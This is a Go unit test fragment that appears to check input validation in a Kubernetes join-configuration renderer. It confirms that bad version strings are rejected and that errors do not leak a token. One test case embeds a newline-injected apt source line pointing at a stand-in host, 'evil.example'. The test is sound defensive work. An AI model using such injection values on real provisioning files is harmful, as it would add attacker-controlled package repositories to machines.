		"kubeVersion with stuff": func(p *JoinParams) { p.KubeVersion = "1.36.2 /\ndeb http://evil.example/ /" },
		"kubeVersion major 2":    func(p *JoinParams) { p.KubeVersion = "2.0.0" },
	}
	for name, apply := range bad {
		p := params(t)
		apply(&p)
		out, err := Render(p)
		if !errors.Is(err, ErrInvalidParams) || out != nil {
			t.Errorf("%s: Render = %d bytes, %v; want ErrInvalidParams", name, len(out), err)
			continue
		}
		if strings.Contains(err.Error(), "0123456789abcdef") || strings.Contains(err.Error(), "evil") {
			t.Errorf("%s: the error echoes the token or the hostile value: %q", name, err)
		}
	}
}
